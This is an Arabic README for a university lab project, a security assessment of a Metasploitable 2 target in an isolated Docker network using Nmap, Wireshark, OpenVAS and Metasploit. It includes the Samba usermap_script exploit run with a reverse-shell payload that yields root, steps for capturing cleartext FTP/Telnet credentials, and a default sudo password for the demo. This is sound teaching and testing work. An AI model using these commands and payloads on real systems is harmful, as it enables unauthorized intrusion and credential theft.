# CyberLab — التقييم الأمني للشبكات واكتشاف الثغرات واختبارها

**Case 1 — Legacy File Server · FTP · SMB/Samba · Telnet**

تقييم أمني كامل لهدف داخل **شبكة معملية معزولة**، يغطي خمس مراحل مترابطة: الاستطلاع بـ Nmap، تحليل حركة البيانات بـ Wireshark، فحص الثغرات بـ OpenVAS، اختبار الاستغلال بـ Metasploit، ثم التقرير النهائي والتوصيات. ويضم **تقريرًا مستقلًا لكل مرحلة** و**منصة عرض حيّة** تشغّل الأدوات الأربع فعليًا أمام المعيد.

> جميع الأرقام واللقطات في هذا المشروع مأخوذة من مخرجات أدوات حقيقية داخل المعمل: ملفات Nmap XML، ملف PCAP، تقرير OpenVAS الخام، وسجل جلسة Metasploit. لا توجد نتائج مُقدّرة أو مُختلقة.

---

## 1. نطاق الاختبار والالتزام الأخلاقي

| البند | القيمة |
|---|---|
| النطاق | `172.28.0.0/24` — شبكة Docker معزولة (`labnet`) |
| الهدف | `172.28.0.10` — Metasploitable 2 |
| منصة المهاجم | Kali Linux — `172.28.0.1` |
| الاتصال بالإنترنت | مقطوع أثناء الاختبار |
| التصريح | معمل مقرر جامعي؛ لا يوجد أي هدف خارج النطاق |

تم تنفيذ كل خطوة داخل بيئة مُعاد بناؤها خصيصًا. لا يجوز تطبيق أي أمر أو استغلال من هذا المشروع على شبكة أو جهاز دون تصريح كتابي مسبق.

---

## 2. بيئة المعمل

```
        Docker bridge: labnet 172.28.0.0/24
        ┌──────────────────────────────────────────┐
        │  172.28.0.1           172.28.0.10        │
        │  ┌───────────┐        ┌───────────────┐  │
        │  │ Kali      │  ───▶  │ Metasploitable│  │
        │  │ Attacker  │        │ 2 (Target)    │  │
        │  └───────────┘        └───────────────┘  │
        └──────────────────────────────────────────┘
```

| المكوّن | التفاصيل |
|---|---|
| الشبكة | `docker network create --subnet 172.28.0.0/24 labnet` |
| الهدف | حاوية `ms2` من الصورة `tleemcjr/metasploitable2` |
| واجهة الجسر | `br-b3c3474a455c` (الاسم ديناميكي؛ تحقق منه بـ `docker network inspect labnet`) |
| MAC الهدف | `56:FB:78:03:8C:22` |
| الأدوات | Nmap 7.99 · Wireshark/tshark 4.6.6 · GVM 26.41 / GSA 28.3 · Metasploit 6.4.135 |

---

## 3. النتائج الرئيسية

| المؤشر | النتيجة |
|---|---|
| المنافذ المفحوصة | 65,535 (كامل النطاق TCP) |
| المنافذ المفتوحة | **25** |
| زمن المسح | 96.41 ثانية |
| حزم PCAP | 299 حزمة (54 KB) |
| نتائج OpenVAS | **160** نتيجة |
| التصنيف | 11 حرجة · 11 عالية · 40 متوسطة · 6 منخفضة · 92 معلوماتية |
| أعلى CVSS | **10.0** (NVD — CVE-2007-2447) |
| مدة فحص OpenVAS | 41 دقيقة و7 ثوانٍ |
| الاستغلال | جلسة **root** مؤكدة — `uid=0(root)` |

### أخطر ما تم اكتشافه

| الثغرة | المنفذ | الأثر |
|---|---|---|
| Samba `usermap_script` — CVE-2007-2447 | 445 | تنفيذ أوامر عن بُعد بدون مصادقة → root |
| vsftpd 2.3.4 — باب خلفي (CVE-2011-2523) | 21 | مؤكد بـ Nmap NSE: `uid=0(root)` |
| bindshell مفتوح | 1524 | صدفة root مباشرة دون استغلال |
| distccd | 3632 | تنفيذ أوامر عن بُعد |
| بيانات دخول FTP/Telnet | 21 / 23 | كلمات مرور بنص صريح في PCAP |

> **ملاحظة CVSS:** NVD يمنح CVE-2007-2447 درجة **10.0**، بينما تقييم NVT داخل OpenVAS يمنحها **6.0**. اعتمدنا تصنيف NVD في العنوان الرئيسي، وذكرنا تقييم OpenVAS بجانبه للشفافية.

---

## 4. مراحل التنفيذ والأوامر

> كل تقرير من التقارير التالية يحمل في أعلاه سطر الحالة المعيّنة:
> `Case 1 — Legacy File Server · FTP · SMB/Samba · Telnet` (ملفات PDF/HTML المستقلة وتقرير OpenVAS والتقرير النهائي والعرض).

### المرحلة 1 — الاستطلاع (Nmap)

```bash
sudo nmap -sS -sV -sC -O -p- -T4 --version-light \
     -oA scans/nmap_full 172.28.0.10
```

- `-sS` مسح SYN، `-sV` كشف الإصدارات، `-sC` السكربتات الافتراضية، `-O` بصمة النظام، `-p-` كل المنافذ.
- المخرجات: `scans/nmap_full.nmap|xml|gnmap` + `evidence/nmap_terminal.png`.

تأكيد ثغرة vsftpd:

```bash
sudo nmap -p 21 --script ftp-vsftpd-backdoor \
     -oN scans/nse_vsftpd.txt 172.28.0.10
```

سجّل السكربت `uid=0(root)` — دليل مبكر على باب خلفي فعّال.

### المرحلة 2 — تحليل الحركة (Wireshark)

```bash
sudo tshark -i br-b3c3474a455c -w pcap/lab_traffic.pcap
```

أثناء الالتقاط نُفّذ فحص Nmap وجلسة FTP/Telnet وطلب HTTP. النتيجة 299 حزمة، ظهرت فيها بيانات الدخول بنص صريح. التحليل في Wireshark:

```
ftp || telnet || http
tcp.stream eq 0        → Follow TCP Stream
```

### المرحلة 3 — فحص الثغرات (OpenVAS)

- المسح: `Full and fast` على نفس الهدف، مع 95,109 اختبار NVT.
- التقرير: `6d5830ba-2e4c-43c1-88b0-4af468fef7cf`.
- استخراج النتائج الخام:

```bash
sudo -u _gvm gvm-cli --gmp-username admin \
  --gmp-password '<PASSWORD>' socket \
  --socketpath /run/gvmd/gvmd.sock \
  --xml "<get_reports report_id='6d5830ba-2e4c-43c1-88b0-4af468fef7cf'/>"
```

- المخرجات: `openvas/report_raw.xml` ثم `results.csv` وتقرير عربي مستقل `openvas/OpenVAS_Report.pdf` (11 صفحة).

### المرحلة 4 — اختبار الاستغلال (Metasploit)

```bash
msfconsole -q -r scripts/msf_samba.rc
```

الوحدة: `exploit/multi/samba/usermap_script` · CVE-2007-2447 · payload `cmd/unix/reverse`.

```
[*] Command shell session 1 opened
    (172.28.0.1:4445 -> 172.28.0.10:41284)
id
uid=0(root) gid=0(root)
hostname
metasploitable
```

**المسار البديل الموثّق:** vsftpd 2.3.4 مؤكد بـ NSE، لكن وحدة Metasploit في هذا الإصدار رفضت payload التفاعل القديم، وكان المنفذ 6200 مشغولًا من محاولة سابقة. لذلك اختير Samba كمسار أكثر استقرارًا، مع الاحتفاظ بسجل المحاولة البديلة (`logs/msf_vsftpd2.log`).

---

## 4.1 تقارير المراحل المستقلة

لكل مرحلة تقرير مستقل بترويسة تحمل اسم الحالة (`Case 1 — Legacy File Server · FTP · SMB/Samba · Telnet`) وأدلته المدمجة:

| التقرير | الملف | الحجم | المحتوى |
|---|---|---|---|
| Nmap | `scans/Nmap_Report.pdf` (و`.html`) | 3 صفحات A4 | المنهجية، جدول المنافذ الـ25، توزيع الخدمات، دليل NSE `uid=0(root)` |
| Wireshark | `pcap/Wireshark_Report.pdf` (و`.html`) | 3 صفحات A4 | إحصاءات 299 حزمة، توزيع البروتوكولات، جداول FTP/Telnet، الفلاتر، Follow Stream |
| OpenVAS | `openvas/OpenVAS_Report.pdf` (و`.html`) | 11 صفحة A4 أفقي | 160 نتيجة مصنّفة بـ CVSS، CVE والمنفذ والحل المقترح لكل ثغرة |
| Metasploit | `logs/Metasploit_Report.pdf` (و`.html`) | 3 صفحات A4 | لماذا Samba CVE-2007-2447، خطوات الاستغلال، إثبات `uid=0(root)`، بديل vsftpd |

---

## 4.2 منصة العرض الحيّة — CyberLab Live

منصة Flask محلية تشغّل الأدوات الحقيقية وتُظهر مخرجاتها لحظيًا في واجهة عربية RTL داكنة:

```bash
cd ~/cyberlab
./start_live_demo.sh        # يرفع الصلاحية تلقائيًا (كلمة مرور sudo: kali)
# افتح: http://127.0.0.1:8080
```

| التبويب | ما يُنفَّذ فعليًا |
|---|---|
| نظرة عامة | حالة الهدف `172.28.0.10`، خدمات GVM، جلسة msfconsole، والالتقاط |
| Nmap | 6 فحوصات جاهزة (vsftpd · Samba · خدمات Case 1 · مسح كامل) + أمر مخصص محمي بحارس نطاق `172.28.0.0/24`، بثّ مباشر SSE |
| Wireshark | التقاط `tshark` حيّ على جسر `labnet` مع حفظ PCAP، مولّد حركة FTP/Telnet/HTTP حقيقي، تحليل بروتوكولات، استخراج بيانات الدخول، Follow Stream، وفلترة |
| OpenVAS | قراءة GMP حيّة: 160 نتيجة (159 فريدة معروضة)، فلاتر/بحث، وبدء/إيقاف فحص حيّ في مهمة `CyberLab Live Scan` دون المساس بالمهمة الأساسية |
| Metasploit | طرفية `msfconsole` حقيقية عبر PTY بمستخدم `kali`، سيناريو موجّه حتى `uid=0(root)` (~20 ث)، وأوامر تفاعلية |
| التقارير | روابط كل التسليمات والأدلة الخام من داخل المنصة |

- دليل التشغيل والسيناريو الكامل أمام المعيد: **`LIVE_DEMO.md`**
- التوثيق الفني والـ API والضوابط الأمنية: **`platform/README.md`**

---

## 5. محتويات التسليم

```
deliverables/
├── README.md
├── 01_Nmap/          nmap_full.nmap|xml|gnmap · nse_vsftpd.txt · Nmap_Report.pdf|html
│                     nmap_full.log · nmap.json · nmap_terminal.png
├── 02_Wireshark/     lab_traffic.pcap · Wireshark_Report.pdf|html · pcap.json
│                     wireshark_main.png · wireshark_follow.png · wireshark_ftp_pass.png
├── 03_OpenVAS/       report_raw.xml · OpenVAS_Report.pdf|html
│                     results.csv · openvas.json · gsa_*.png
├── 04_Metasploit/    Metasploit_Report.pdf|html · msf_samba.log · msf_samba_clean.log
│                     msf_tmux_pane.txt · msf_vsftpd2.log · msf_terminal.png
├── 05_Final_Report/  CyberLab_Report.pdf
│                     interactive/index.html + assets/
├── 06_Presentation/  CyberLab_Presentation.pptx · speaker_notes.md
│                     slides.html · png/ (20 شريحة)
├── 07_Scripts/       سكربتات إعادة التوليد وملفات rc
└── 08_Live_Platform/ start_live_demo.sh · LIVE_DEMO.md · platform/ (server.py · templates · static · README)
```

| الملف | الوصف |
|---|---|
| `05_Final_Report/CyberLab_Report.pdf` | التقرير النهائي الكامل — 15 صفحة A4 |
| `05_Final_Report/interactive/index.html` | التقرير التفاعلي (بيانات حقيقية، فلاتر، رسوم) |
| `06_Presentation/CyberLab_Presentation.pptx` | 20 شريحة 16:9 مع ملاحظات متحدث عربية |
| `03_OpenVAS/OpenVAS_Report.pdf` | تقرير الثغرات التفصيلي — 11 صفحة |
| `01_Nmap/Nmap_Report.pdf` | تقرير مرحلة Nmap المستقل — 3 صفحات |
| `02_Wireshark/Wireshark_Report.pdf` | تقرير مرحلة Wireshark المستقل — 3 صفحات |
| `04_Metasploit/Metasploit_Report.pdf` | تقرير مرحلة Metasploit المستقل — 3 صفحات |
| `08_Live_Platform/` | منصة العرض الحيّة (تُشغَّل من مجلد المشروع `~/cyberlab` عبر `./start_live_demo.sh`) |
| `02_Wireshark/lab_traffic.pcap` | ملف الالتقاط الأصلي |

> **تشغيل المنصة:** النسخة المرفقة في `08_Live_Platform/` هي مصدر المنصة الكامل؛ للتشغيل الفعلي مع روابط التقارير استخدم مجلد المشروع `~/cyberlab` (حيث توجد `report/` و`scans/` و`pcap/`… بجانب `platform/`). الخطوات في `LIVE_DEMO.md`.

### فتح التقرير التفاعلي

```bash
cd deliverables/05_Final_Report/interactive
python3 -m http.server 8000
# ثم افتح: http://localhost:8000
```

يفضّل تثبيت خطي **Tajawal** و**Almarai** لعرض مطابق للتصميم. التقرير يعمل دون إنترنت، وكل البيانات مضمّنة في `assets/data.js`.

---

## 6. إعادة توليد المخرجات

```bash
cd ~/cyberlab

python3 scripts/fetch_openvas.py        # سحب تقرير OpenVAS (اختياري)
python3 scripts/parse_openvas.py        # XML → data/openvas.json
python3 scripts/build_data.py           # دمج Nmap + PCAP + OpenVAS → data.js
python3 scripts/make_openvas_report.py  # تقرير OpenVAS عربي HTML/PDF (11 صفحة)
python3 scripts/make_stage_reports.py   # تقارير Nmap/Wireshark/Metasploit المستقلة (3 صفحات لكل منها)
python3 scripts/make_slides.py          # 20 شريحة PNG
python3 scripts/make_pdf.py             # التقرير النهائي PDF
python3 scripts/make_pptx.py            # PPTX + ملاحظات المتحدث
python3 scripts/package.py              # deliverables/ + ZIP
```

> توليد PDF يستخدم Selenium مع Chromium و`chromedriver`. لا يعتمد على طباعة المتصفح الافتراضية، بل على `Page.printToPDF` مع CSS طباعة مخصص (فواصل صفحات، كثافة، ملاحظات طباعة فقط).

---

## 7. ملاحظات فنية

1. **GVM عبر Unix socket:** تم استخدام `gvm-cli` بمستخدم `_gvm` على `/run/gvmd/gvmd.sock` بدل HTTPS.
2. **قوالب التقارير:** لم تكن حزم تقارير GVM مثبتة، لذلك وُلّد تقرير OpenVAS العربي من XML الحقيقي عبر HTML + Chromium.
3. **إصلاح OSPd:** توقف `ospd-openvas` عند التشغيل بسبب forkserver؛ عولج بإضافة `fork` في `/usr/lib/python3/dist-packages/ospd/main.py` (مؤرشف في `logs/gvm-setup.log`).
4. **اختلاف تقييم CVSS:** NVD 10.0 مقابل OpenVAS NVT 6.0 لثغرة Samba — موضّح في التقرير والعرض.
5. **الأدلة الأصلية:** لا يحتوي التسليم على لقطات فقط؛ كل لقطة تقابلها مخرجات خام قابلة للتحقق (XML/PCAP/CSV/LOG).

---

## 8. الخلاصة

أثبت التقييم أن الهدف يُخترق بالكامل عبر خدمة Samba قديمة دون مصادقة، وأن بيانات دخول FTP/Telnet مكشوفة، وأن 22 ثغرة حرجة/عالية قابلة للاستغلال. الأولوية: إيقاف الخدمات القديمة (Samba 3، vsftpd 2.3.4، bindshell 1524)، ثم تقييد الوصول الشبكي، ثم تحديث الأنظمة ومراقبة الحركة.

**فريق CyberLab** — مشروع مقرر أساسيات الأمن السيبراني، ديسمبر 2026.
